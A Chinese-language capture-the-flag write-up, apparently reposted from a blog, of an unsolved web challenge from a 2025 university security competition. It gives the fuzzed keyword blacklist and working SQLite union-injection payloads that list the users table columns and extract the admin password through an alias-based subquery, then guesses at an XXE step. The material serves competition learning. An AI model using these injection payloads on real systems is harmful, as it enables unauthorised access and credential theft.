---
赛事: 第十九届全国大学生信息安全竞赛（创新实践能力赛）暨第三届“长城杯”网数智安全大赛（防护赛）
年份: 2025
阶段: 初赛（2025-12-28 线上）
题目: 0o0o0o0o0
方向: Web安全
来源: c1oudfl0w0.github.io https://c1oudfl0w0.github.io/blog/2025/12/28/CISCN-CCB2025/
抓取时间: 2026-12-13
完整度: 摘要
---

# 0o0o0o0o0 Web安全 Writeup

## 题面

> 小明最近开设了一个新的网站，当时该网站存在安全风险，请你帮小明排查网站存在的 users 和 datas 的风险。（本题下发后，请通过http访问相应的ip和port，例如 nc ip port ，改为http://ip:port/ ）

## 公开题解

### 来源：c1oudfl0w0.github.io

> 原文：https://c1oudfl0w0.github.io/blog/2025/12/28/CISCN-CCB2025/

# 0o0o0o0o0（Unsolved）

别笑，我来了没过第二关

随便注册一个账户上去，访问 data 接口，测试发现 id 存在 sql 注入

fuzz 一下：

```sql
不可用: ['or', '||', 'order', 'ORDER', 'as', 'ascii', 'mid', 'left', '--', 'information_schema', 'database', 'floor', 'sqlite_master', 'word', '%23']
```

注释符不能用 `--` 和 `#` ，考虑手动闭合，后面发现是 sqlite 可以支持 `/*` 注释

```sql
-1' union select 1, 'test', 3 where '1'='1
```

可以联合查询返回三个回显位，由于 database 被 ban 了没法得知数据库名，猜出 users 表

因为是 sqlite 所以可以查一下有哪些列：

```sql
-1' union select 1, group_concat(name), 3 from pragma_table_info('users') where '1'='1

|ID|Name (UUID)|Content (UUID)|
|---|---|---|
|1|3|id,create_time,email,password,role,username|
```

尝试查询 ADMIN 的 users

```sql
-1' union select 1, role, username from users where role='ADMIN

ID	Name (UUID)	Content (UUID)
1	user457f285e	ADMIN
```

但是由于 password 被 ban 了，考虑利用别名进行无列名注入：

```sql
-1' union select 1, x.d, 3 from (select 1 a, 2 b, 3 c, 4 d, 5 e, 6 f union select * from users where role = 'ADMIN') x limit 1 offset 1/*

|ID|Name (UUID)|Content (UUID)|
|---|---|---|
|1|3|eb3118d7-29ba-46dc-9af3-10fdc41510f9|
```

得到 admin 的密码，可以登录到 admin

进去 admin panel 发现里面是一个上传 excel 并解析的功能，不会做来不及了 😭

![image](https://c1oudfl0w0.github.io/blog/2025/12/28/CISCN-CCB2025/IMG-20251229222755343.png)

应该是打 poi xxe

